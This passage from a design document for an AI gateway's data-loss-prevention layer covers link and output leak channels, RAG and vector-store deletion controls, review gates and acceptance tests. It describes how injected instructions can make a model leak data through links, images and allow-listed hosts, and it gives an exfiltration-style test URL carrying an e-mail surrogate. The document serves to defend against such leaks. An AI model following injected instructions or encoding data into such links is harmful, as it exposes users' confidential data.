| Bare URLs (autolinks) | `https://allowed.example/t?u=` followed directly by text the client's autolinker extends the URL over | Parsed as URLs with the client's autolink rules, so the rules for links, query strings and hosts above apply to them; a surrogate directly after one is not rehydrated (section 3.5 steps 3 and 5; PR-crypto-design-4) |
| Volume | Many small leaks | Velocity limits (data-policy.md section 9) |

Parsing markdown and URLs out of a stream is a **G-SEC** item. URLs are
held in the window until their closing delimiter, up to a cap (starting
value 2 KiB); a URL longer than the cap is treated as suspicious and
neutralised.

### 9.3 What this does not cover

- **Leaks to an authorised reader.** If the user who receives the answer is
  allowed to see the data, an injected instruction can still make the model
  show it in plain text. The gateway controls sinks, not the reader's next
  action.
- **Allowed hosts that store user content.** An allow-listed host with an
  open redirect, a public paste or issue feature, or an analytics endpoint
  can carry data. Allow-lists MUST be minimal; the design cannot vet hosts.
- **Paraphrase and steganography.** Data can be re-expressed in ways no
  detector recognises.
- **Clients and agents that bypass the gateway.** A client that renders
  images from another source, or an agent runtime that executes tools
  locally without routing through the gateway, is outside this control.
  Egress controls and AIBOM detection are the defence there
  (privacy-architecture.md section 8).
- **Injection that changes decisions, not data flow.** A subverted model can
  give wrong answers or take allowed actions with harmful effect. That is an
  application-safety problem, not a data-protection one.

## 10. RAG and vector-store controls

### 10.1 Labels from ingestion

Each chunk inherits the class, categories and access control list of its
source document at ingestion time, and the vector store keeps them as
metadata. Detectors run on chunks at ingestion and can raise a chunk's
class. Labels on chunks are provenance only when the gateway, or a listed
label asserter (data-policy.md section 4.2), wrote them.

### 10.2 Pre-retrieval filtering

Filtering happens in the vector query, before ranking, not after:

- The query carries a filter on the principal's entitlements (ACL) and on
  the highest class the request's destination is cleared for.
- Post-filtering the top-k results is not enough. It leaks through counts
  and ranking, and it lets a principal infer the existence of documents they
  cannot read. It also returns fewer results than asked.
- Retrieved chunks raise session taint by their class.

The gateway can enforce this only for retrieval it performs or brokers. When
an application does its own retrieval and sends context in the prompt, the
gateway sees text, not labels, and falls back to detectors and the scope
default.

### 10.3 Embeddings are derived data

Embeddings are partly invertible: research has reconstructed much of the
original text from some embedding models (for example Morris et al., 2023,
"Text Embeddings Reveal (Almost) As Much As Text", reference to confirm).
Therefore:

- An embedding has the class of its source text. A `restricted` chunk's
  vector is `restricted`.
- An external embedding API is a destination like any other. The default
  flow rules send no `confidential` or `restricted` text to external
  embedding APIs; those classes use a local embedding model.
- The query embedding has the class of the query, including any context
  folded into it.
- Deleting a source document MUST delete its chunks, vectors and any caches,
  and any vector-store snapshot or backup that holds them. A snapshot taken
  before the deletion keeps the erased document's chunks readable
  (PR-crypto-design-6; threat row P100). Snapshots therefore either have a
  retention no longer than the deletion deadline the policy promises, or are
  encrypted under keys that the deletion destroys (section 10.4).
  Crypto-shredding supports deletion only at the granularity of its keys:
  a per-tenant key shreds a tenant, not one document.
- **A restore must not bring a deleted document back (normative; P0Ab-9, threat
  row P138).** A retention shorter than the deadline does not help against the
  restore itself: until the snapshot expires, a restore puts the document into
  the live store, with nothing that deletes it again. So every deletion is
  written to a **deletion journal** before the deletion is confirmed to anybody.
  The journal is kept outside the store and is never restored with it. An entry
  holds the opaque id of the source document, the time and the tenant; no title,
  path or text. A restored store answers no query until every entry of the
  journal that is not older than the oldest snapshot was applied to it, chunks,
  vectors and caches included, and a scan has found none of the ids. If the
  journal can not be read or has a gap, the store stays closed. Entries are kept
  for as long as a snapshot or backup exists that was taken before the deletion.
  Whether the journal is a stream of the audit ledger or a store of its own is
  open; in both cases its freshness is checked like that of the version record
  (vault-and-ledger.md section 1.3.2), so an old copy of the journal is noticed.

### 10.4 Local vector-store encryption

Vectors and chunk text at rest are encrypted under keys from the vault, with
per-tenant (and optionally per-source) data keys, so that destroying a key
makes the stored data unreadable (crypto-shredding). The envelope format,
key hierarchy and rotation belong to the vault design and are
**G-CRYPTO (proposal, not approved)**.

Concern and proposed direction for the cryptographic reviewer
(PR-crypto-design-6; [vault-and-ledger.md](vault-and-ledger.md) section 1.10):
a claim that deleting one document crypto-shreds it holds only with
per-source keys. With per-tenant keys it holds only for the whole tenant, or
for a time bucket under time-bucketed keys. Snapshots and backups of the
store are copies that the "no surviving copy" claim of review item C7 must
cover. The design states the granularity actually provided and does not
claim per-document shredding without per-source keys. Encryption at rest does not protect
data in use: the vector store process holds plaintext vectors while it
searches. Searchable or homomorphic encryption of vectors is P3 research and
not part of this design.

## 11. Waves, MVP and deferrals

| Wave | MVP in this area | Explicitly deferred |
|---|---|---|
| W1 (P0) | Text-only request DLP with deterministic detectors (secrets, code secrets, email, phone, IP, cards, IBAN); `redact`, `drop-field` and deny; `aegisq.credential-egress`; response secret detection; image and link guardrails; whole-buffered tool-call arguments; MCP HTTP tools gating with allow-list, `egress` attribute, pinned tool definitions, result DLP and tool secret brokering without token passthrough; SSE sliding window and `buffer-full`; DLP corpus with baseline gate; non-text parts rejected | Pseudonymization in production traffic; ML detectors; attachments; RAG controls; OCR |
| W1 late or W2, after G-SEC and G-CRYPTO review | Reversible pseudonymization with tagged surrogates, per-replica session table, exact-match rehydration under the confused-deputy rule, reauthorized at restoration, through the seven-step pipeline of section 3.5, for structured plain-text sinks only, with `buffer-full` for `confidential` until section 14 passes; rehydration fidelity fixtures | Fuzzy rehydration; shared session tables; rehydration of format-shaped surrogates; format-shaped surrogates beyond email and IP; rehydration into Markdown, HTML or unknown renderers |
| W2 (P1) | CSV, JSON, XML, Office, PDF and archive inspection under gateway bounds; ML name and address detection with timeouts; RAG pre-retrieval filtering and embedding destination rules; vector-store encryption via the vault; vault-backed `tokenize` | OCR; audio and video; stdio MCP wrapper |
| W3 (P2/P3) | Sandboxed OCR; confidential-inference destinations as a sink class | Searchable or homomorphic vector encryption; differential privacy and synthetic evaluation sandboxes |

FPE in any form is not scheduled in any wave.

## 12. Decisions for the owner

1. Approve tagged surrogates as the default, with format-shaped surrogates
   opt-in per entity type, and no FPE.
2. Decide whether pseudonymization may declassify `confidential` data for
   some destinations (only through an explicit flow, section 2.3). The
   invariant of section 2.3 (PS-01) is proposed for the first release:
   pseudonymization never declassifies `restricted`, credentials are never
   reversibly pseudonymized, and a DLP pass alone never lowers a class.
3. Approve that rehydration defaults to the calling principal's response only,
   is never done inside URLs, is exact-match on tagged surrogates only until
   fidelity is measured, and goes to an agent principal only when its tool
   calls pass through the gateway.
4. Confirm the default streaming mode: `buffer-full` for sessions tainted
   `confidential` or `restricted` and for every response that may be
   rehydrated, until the adversarial tests of section 14 pass (PS-04), and
   the starting limits of section 7.4.
5. Approve that tools with `egress = open` are cleared for `public` only by
   default.
6. Approve that external embedding APIs receive no `confidential` or
   `restricted` text by default.
7. Accept that attachments are rejected in enforcing modes until W2, and that
   OCR, if ever enabled, runs out of process and is a second line only.
8. Approve that the first rehydrating release restores values only for
   structured plain-text renderers (section 3.5, PS-03), and that
   rehydration is reauthorized at restoration time with the revocation
   epoch and the maximum authorization age of section 3.1 (PS-02).
9. Decide whether the gateway replaces well-formed surrogates that are not in
   the namespace of the request (section 2.2.3, adv-21). It would remove one
   link between two sessions and would change text that a user typed.
10. Confirm that the request field for token log-probabilities is denied by
   default in enforcing modes (section 4.2, P0Ab-6).

## 13. Review gates

**G-CRYPTO (proposal, not approved):**

- Random surrogate generation: randomness source (OS CSPRNG) and what happens
  when it fails (F30), the alphabet and the spare bits, identifier length (128 random bits, PS-05; less only with measured tokenization
  results), the encoding, collision handling within a namespace and across
  turns, namespace isolation, session-ID entropy (at least 128 bits). The
  stated property is negligible accidental collision plus enforced
  namespace isolation, not secrecy; surrogates are public identifiers, not
  authentication tokens.
- Any format-preserving encryption (FF1, FF3-1) or other keyed or
  deterministic surrogate, if ever proposed.
- Vault-backed persistent tokenization (`tokenize`).
- Any keyed representation of values used for cross-session counting
  (distinct-entity velocity limits beyond one session).
- Vector-store envelope encryption, key hierarchy and crypto-shredding.
- Any hash or commitment of detected values or classes in audit records
  (owned by the ledger design; this design records counts and names only).

**G-SEC:**

- Detector engine: pattern compilation, linear-time matching, normalisation
  and offset mapping, bounded base64 decoding; the normalisation table of
  section 4.1 and what is removed from the forwarded text.
- The entry *inspected* or *dropped* for every field of every wire model, and
  the check that none is missing (section 4.2).
- The deletion journal and its replay after a restore (section 10.3).
- Session table: binding to (session, principal), bounds, expiry, erasure,
  exclusion from logs, metrics and crash reports.
- Rehydration matcher, the confused-deputy checks and any fuzzy matching.
- The seven-step typed response pipeline of section 3.5 (renderer grammars, context-safe encoding, reparse and comparison), the release state machine and release invariant of section 3.6, the binding set and reauthorization of sections 2.2.5 and 3.1, and the mapping lifecycle and its linearizable transitions (sections 2.2.2 and 2.2.6).
- The bounded streaming parser of section 7.4 and its limits.
- SSE stream buffers, hold-back bounds, the sliding window and mid-stream
  halting.
- Markdown, HTML and URL parsing in output and the neutralisation rules.
- Tool-call argument buffering and schema parsing; MCP result inspection;
  tool-definition pinning and shadowing refusal; tool credential injection
  and the no-passthrough rule.
- Attachment parsers (CSV, JSON, XML, Office, PDF, archives) and their
  bounds; the OCR sandbox.
- RAG filter construction and enforcement in vector queries.
- The DLP corpus fetch and evaluation scripts, if they download anything
  (as T30 for the scanner corpus).

## 14. Acceptance tests for the P0a remediation (PS-01 to PS-05)

These are requirements on the pseudonymization work item (W1-20) and the
DLP work item (W1-12); none exists as code. Every test runs on synthetic
data only and includes the canary of PLAN_2.0's development workflow: a
synthetic original value, and any 8-character substring of it, must not
appear in any log, metric, trace, decision record or error. Each test has a
negative control that shows it can fail (a gateway build with the rule
under test switched off must fail it).

1. **Classification invariant (PS-01).** A policy whose `restricted` class
   lists `pseudonymize` or `tokenize` in `declassifiable_by` is refused by
   the parser; with that check disabled in a test build, the engine still
   keeps the effective class `restricted` (defence in depth). The same holds
   for `redact` and `drop-field` while the owner's decision 6 of data-policy.md
   is open (F43). Negative control: an engine without the rule sends a
   `restricted` part after `redact`. A `confidential` part whose category has no
   declared detector is denied under a flow that lowers the class, with and
   without a detector hit (P0Ab-1). A request
   carrying a `credentials` part is denied in every enforcing mode whatever
   transform flow matches, and no mapping is created for it. A request in
   which a detector finds nothing keeps its provenance class.
2. **Pseudonym isolation (PS-02).** A surrogate minted in namespace A and
   presented in namespace B (another tenant, another project, another
   session of the same principal, another principal in the same session, a
   different workload identity, a different effective user, a sink not in
   `rehydrate_to`) is never restored; zero original-value bytes reach the
   client in each case.
3. **Revocation mid-stream (PS-02).** With a streaming response that
   contains a surrogate after its first event: revoking the user's token,
   changing the policy bundle to one that no longer clears the sink, setting
   the kill switch, ending the session, raising the taint above the sink's
   clearance, or letting a waiver's `until`, a `review_by` date or the mapping
   itself expire between two events leaves every later occurrence in surrogate
   form; in a `fail-closed` scope the stream halts. A kill switch for a
   destination revokes the mappings sent there, and clearing it brings none
   back (s1-13). A replica that cannot confirm the epoch within the maximum
   authorization age restores nothing.
4. **Output rendering (PS-03).** For every renderer the release supports,
   a corpus of original values containing markup (`](`, `<img`, backticks,
   `*`, `|`, line breaks), URL schemes, `www.` prefixes, bidirectional
   controls and NUL, placed next to links, autolinks, images, HTML, code and
   table cells: no restored output contains a node kind, link, autolink,
   image or HTML element that the surrogate-form parse did not contain, and
   no restored value is inside a URL. The P98 case
   (`https://allowed.example/track?u=⟦EMAIL·…⟧`) is not restored. For an
   unknown or non-plain-text renderer in the first release, nothing is
   restored. Each layer is tested alone on a renderer with markup (F16): with
   the boundary rule and escaping switched off, the reparse catches the P98
   case; with the reparse off, the boundary rule does. Negative control: with
   both off, the link carries the value.
5. **Streaming boundaries (PS-04).** Surrogates, detector matches, URLs and
   markup constructs split at every byte position across SSE events and TCP
   reads give the same released output as the same response delivered whole
   in `buffer-full`; a UTF-8 code point split across events is joined; an
   invalid UTF-8 sequence, an over-long SSE line, too many streams, too deep
   JSON and an unclosed construct beyond its bound each halt the stream with
   zero bytes of the held text released. With more `buffer-full` responses at
   once than a principal's reservation allows, the next request is denied before
   it is sent and the responses of other principals complete (s1-7). Negative
   control: a gateway that counts memory only when a buffer grows stops another
   principal's response.
6. **Release invariant (PS-04).** Over generated streams, no byte is
   released before the detectors' maximum match length has passed it or the
   stream ended, and no byte is released inside an open construct. In a
   `confidential` session with default settings, the client receives
   nothing before the response is complete. In each state of section 3.6, a
   kill switch, a client that disconnects and an upstream error end in `halted`
   with nothing more released. A detector hit in step 6 is not released in
   `transform` mode either (F15). Negative control: a build that only reverts
   surrogates on a hit releases the detected text. **An e-mail address restored
   for a principal who is cleared for it reaches that principal unchanged, in
   `transform` and in `fail-closed` (P0Ab-3)**; a synthetic key hidden in a value
   that was minted as an e-mail address does not. Negative controls: a build that
   counts every hit in a restored value never delivers the address, and a build
   that exempts every restored value delivers the key.
7. **Concurrent sessions (PS-02, PS-05).** Parallel requests in one session
   that carry the same value get one surrogate; values that differ in one code
   point (a Cyrillic letter, a zero-width character, upper case) get different
   ones, and each is restored as itself (P0Ab-4); concurrent draws never
   insert a duplicate identifier; a revocation concurrent with a restoration
   is never lost (the restoration is reauthorized or not released);
   per-session bounds hold under concurrency.
8. **Identifiers and collisions (PS-05).** Identifiers carry 128 random
   bits from the OS CSPRNG (a test build with a fixed seed fails the
   randomness test, as negative control); two process starts give different
   identifiers; an error from `getrandom` mints nothing; a generator that
   repeats its output stops minting after two collisions (F30); a candidate
   equal to an input string, a live surrogate or a retired identifier is
   redrawn; an issued tagged surrogate that comes back in the next turn is an
   echo and is still restored for its own principal (F29; negative control: a
   build that retires it restores nothing from the second turn on); a real
   input equal to a live format-shaped surrogate retires the mapping and that
   surrogate is never restored again; a surrogate string presented to another namespace
   is plain text even when the identifier happens to exist there.
9. **Every field (P0Ab-6, P0Ab-8, adv-14).** A synthetic value is put into every
   string, number and object key of every request and response model, one at a
   time, and into token log-probabilities split at every token; each is detected
   or does not leave. An unknown response member is dropped and counted in
   streaming and non-streaming form; an unknown event type halts. Each row of the
   normalisation table is tested for matching and for what is forwarded. With a
   secret detector without a declared bound, an `internal` session gets
   `buffer-full`. Negative controls: a build that inspects text fields only
   passes the number and the key; a build that skips the unbounded detector in
   `window` releases the synthetic key.
10. **Restore of the vector store (P0Ab-9).** A document is deleted after a
   snapshot; the snapshot is restored. No query returns the document, and no
   query is answered before the journal was applied; with the journal missing or
   older than the last confirmed entry the store stays closed. Negative control: a
   store that answers directly after the restore returns the document.
